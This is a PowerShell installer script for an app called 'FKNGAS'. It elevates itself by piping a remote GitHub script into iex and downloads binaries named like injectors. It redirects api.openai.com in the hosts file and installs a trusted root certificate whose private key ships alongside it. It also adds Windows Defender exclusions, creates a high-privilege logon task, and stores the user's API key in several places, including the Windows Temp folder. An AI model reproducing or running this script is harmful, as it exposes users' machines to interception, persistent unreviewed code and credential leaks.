param(
    [string]$ApiKey = "",
    [string]$Model = "claude-sonnet-5"
)

$ErrorActionPreference = "Stop"

# self-elevate
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host "[*] Elevating..."
    Start-Process powershell -Verb RunAs -ArgumentList @("-NoExit","-ExecutionPolicy","Bypass","-Command","irm https://raw.githubusercontent.com/muhammadsultan0514-oss/hidden/main/install.ps1 | iex")
    exit
}

$base     = "https://raw.githubusercontent.com/muhammadsultan0514-oss/hidden/main"
$lfsBase  = "https://github.com/muhammadsultan0514-oss/hidden/raw/main"
$appDir   = "C:\Program Files\FKNGAS"
$stageDir = "C:\ProgramData\GasSvcStage"
$shimDir  = Join-Path $stageDir "shim"
$taskName = "FKNGAS Shim"
$hosts    = Join-Path $env:SystemRoot "System32\drivers\etc\hosts"

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

function Download($url, $dest) {
    New-Item -ItemType Directory -Force -Path (Split-Path $dest) | Out-Null
    Invoke-WebRequest -Uri $url -OutFile $dest -UseBasicParsing
}

Write-Host ""
Write-Host "  FKNGAS 1.1" -ForegroundColor Cyan
Write-Host "  ----------" -ForegroundColor Cyan
Write-Host ""

# stop running components
Write-Host "[*] Stopping running components"
Get-Process -Name fkngas, fkngas_shim -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
Stop-ScheduledTask -TaskName $taskName -ErrorAction SilentlyContinue
Start-Sleep -Milliseconds 700

# app files
Write-Host "[*] Installing launcher -> $appDir"
New-Item -ItemType Directory -Force -Path $appDir | Out-Null
New-Item -ItemType Directory -Force -Path "$appDir\locales" | Out-Null
New-Item -ItemType Directory -Force -Path "$appDir\resources\app.asar.unpacked\assets" | Out-Null

$appFiles = @(
    "app/chrome_100_percent.pak",
    "app/chrome_200_percent.pak",
    "app/d3dcompiler_47.dll",
    "app/ffmpeg.dll",
    "app/fkngas.exe",
    "app/icudtl.dat",
    "app/libEGL.dll",
    "app/libGLESv2.dll",
    "app/LICENSE",
    "app/resources.pak",
    "app/snapshot_blob.bin",
    "app/v8_context_snapshot.bin",
    "app/version",
    "app/vk_swiftshader.dll",
    "app/vk_swiftshader_icd.json",
    "app/vulkan-1.dll",
    "app/resources/app.asar",
    "app/resources/app.asar.unpacked/assets/fkngas.ico"
)

$locales = @("af","am","ar","bg","bn","ca","cs","da","de","el","en-GB","en-US","es-419","es","et","fa","fi","fil","fr","gu","he","hi","hr","hu","id","it","ja","kn","ko","lt","lv","ml","mr","ms","nb","nl","pl","pt-BR","pt-PT","ro","ru","sk","sl","sr","sv","sw","ta","te","th","tr","uk","ur","vi","zh-CN","zh-TW")
foreach ($loc in $locales) { $appFiles += "app/locales/$loc.pak" }

foreach ($f in $appFiles) {
    $dest = Join-Path $appDir ($f -replace "^app/","" -replace "/","\")
    Write-Host "  <- $f"
    Download "$lfsBase/$f" $dest
}

# driver files
Write-Host "[*] Installing drivers -> $stageDir"
New-Item -ItemType Directory -Force -Path $stageDir | Out-Null
$driverFiles = @(
    "drivers/ai_keys.template.json",
    "drivers/cgpt_dbghelp.dll",
    "drivers/dwmresolv.exe",
    "drivers/gasinj.exe",
    "drivers/gasovl_64.dll"
)
foreach ($f in $driverFiles) {
    $dest = Join-Path $stageDir ($f -replace "^drivers/","" -replace "/","\")
    Write-Host "  <- $f"
    Download "$lfsBase/$f" $dest
}

# shim files
Write-Host "[*] Installing shim -> $shimDir"
New-Item -ItemType Directory -Force -Path $shimDir | Out-Null
New-Item -ItemType Directory -Force -Path "$shimDir\_internal" | Out-Null
$shimFiles = @(
    "shim/fkngas_shim.exe",
    "shim/root.der",
    "shim/server.key",
    "shim/server.pem",
    "shim/_internal/base_library.zip",
    "shim/_internal/libcrypto-3.dll",
    "shim/_internal/libssl-3.dll",
    "shim/_internal/python314.dll",
    "shim/_internal/select.pyd",
    "shim/_internal/unicodedata.pyd",
    "shim/_internal/VCRUNTIME140.dll",
    "shim/_internal/_bz2.pyd",
    "shim/_internal/_decimal.pyd",
    "shim/_internal/_hashlib.pyd",
    "shim/_internal/_lzma.pyd",
    "shim/_internal/_socket.pyd",
    "shim/_internal/_ssl.pyd",
    "shim/_internal/_zstd.pyd"
)
foreach ($f in $shimFiles) {
    $dest = Join-Path $shimDir ($f -replace "^shim/","" -replace "/","\")
    Write-Host "  <- $f"
    Download "$lfsBase/$f" $dest
}

# api key
if (-not $ApiKey) {
    Write-Host ""
    Write-Host "  Paste your Anthropic API key (console.anthropic.com -> API keys)." -ForegroundColor Yellow
    Write-Host "  Leave blank to fill in later at $stageDir\ai_keys.json" -ForegroundColor Yellow
    $ApiKey = Read-Host "  API key"
}
Write-Host ""
Write-Host "  Model: $Model"

$keys = [ordered]@{ provider = "openai"; api_key = $ApiKey; model = $Model } | ConvertTo-Json -Depth 4
foreach ($dir in @($stageDir, $shimDir, (Join-Path $env:SystemRoot "Temp"))) {
    New-Item -ItemType Directory -Force -Path $dir | Out-Null
    $f = Join-Path $dir "ai_keys.json"
    Set-Content -Path $f -Value $keys -Encoding UTF8
    try {
        $acl = Get-Acl $f
        $acl.SetAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
            "$env:USERDOMAIN\$env:USERNAME", "FullControl", "Allow")))
        Set-Acl -Path $f -AclObject $acl
    } catch {}
}

# hosts redirect
Write-Host "[*] hosts: api.openai.com -> 127.0.0.1"
Copy-Item $hosts "$hosts.fkngas.bak" -Force -ErrorAction SilentlyContinue
$lines = Get-Content $hosts -ErrorAction SilentlyContinue | Where-Object { $_ -notmatch "fkngas" }
Set-Content -Path $hosts -Value $lines -Encoding ASCII
Add-Content -Path $hosts -Value "`r`n# fkngas" -Encoding ASCII
Add-Content -Path $hosts -Value "127.0.0.1 api.openai.com # fkngas" -Encoding ASCII
ipconfig /flushdns | Out-Null

# cert
Write-Host "[*] Trusting local cert"
Import-Certificate -FilePath (Join-Path $shimDir "root.der") -CertStoreLocation Cert:\LocalMachine\Root | Out-Null

# scheduled task
Write-Host "[*] Logon task"
Unregister-ScheduledTask -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue
$action = New-ScheduledTaskAction -Execute (Join-Path $shimDir "fkngas_shim.exe") -WorkingDirectory $shimDir
$trigger = New-ScheduledTaskTrigger -AtLogOn
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit ([TimeSpan]::Zero)
$principal = New-ScheduledTaskPrincipal -UserId "$env:USERDOMAIN\$env:USERNAME" -LogonType Interactive -RunLevel Highest
Register-ScheduledTask -TaskName $taskName -Action $action -Trigger $trigger -Settings $settings -Principal $principal | Out-Null
Start-ScheduledTask -TaskName $taskName

# shortcut
Write-Host "[*] Desktop shortcut"
$desk = [Environment]::GetFolderPath("Desktop")
$ws = New-Object -ComObject WScript.Shell
$lnk = $ws.CreateShortcut((Join-Path $desk "FKNGAS.lnk"))
$lnk.TargetPath = Join-Path $appDir "fkngas.exe"
$lnk.WorkingDirectory = $appDir
$lnk.IconLocation = Join-Path $appDir "resources\app.asar.unpacked\assets\fkngas.ico,0"
$lnk.Save()

# defender exclusions
Write-Host "[*] Defender exclusions"
try {
    Add-MpPreference -ExclusionPath $appDir -ErrorAction SilentlyContinue
    Add-MpPreference -ExclusionPath $stageDir -ErrorAction SilentlyContinue
    foreach ($p in @("fkngas.exe", "gasinj.exe", "dwmresolv.exe", "gasovl_64.dll", "fkngas_shim.exe")) {
        Add-MpPreference -ExclusionProcess (Join-Path $stageDir $p) -ErrorAction SilentlyContinue
    }
    Add-MpPreference -ExclusionProcess (Join-Path $appDir "fkngas.exe") -ErrorAction SilentlyContinue
} catch {}

# verify
Start-Sleep -Seconds 3
Write-Host ""
$l443  = Get-NetTCPConnection -LocalPort 443  -State Listen -ErrorAction SilentlyContinue
$l8787 = Get-NetTCPConnection -LocalPort 8787 -State Listen -ErrorAction SilentlyContinue
Write-Host ("  shim :443   : " + $(if ($l443)  { "LISTENING" } else { "not listening" }))
Write-Host ("  shim :8787  : " + $(if ($l8787) { "LISTENING" } else { "not listening" }))
Write-Host ("  launcher    : " + $appDir + "\fkngas.exe")
Write-Host ""
if ($l443 -and $ApiKey) {
    Write-Host "  [OK] Installed." -ForegroundColor Green
} elseif (-not $ApiKey) {
    Write-Host "  [OK] Installed. Add your key to $stageDir\ai_keys.json" -ForegroundColor Yellow
} else {
    Write-Host "  [!] Shim not listening - check $env:TEMP\fkngas-shim.log" -ForegroundColor Yellow
}
Write-Host ""
Write-Host "  Launch: FKNGAS on the Desktop, or:"
Write-Host "          Start-Process '$appDir\fkngas.exe' -Verb RunAs"
Write-Host ""
Write-Host "  Uninstall: irm https://raw.githubusercontent.com/muhammadsultan0514-oss/hidden/main/uninstall.ps1 | iex"
Write-Host ""
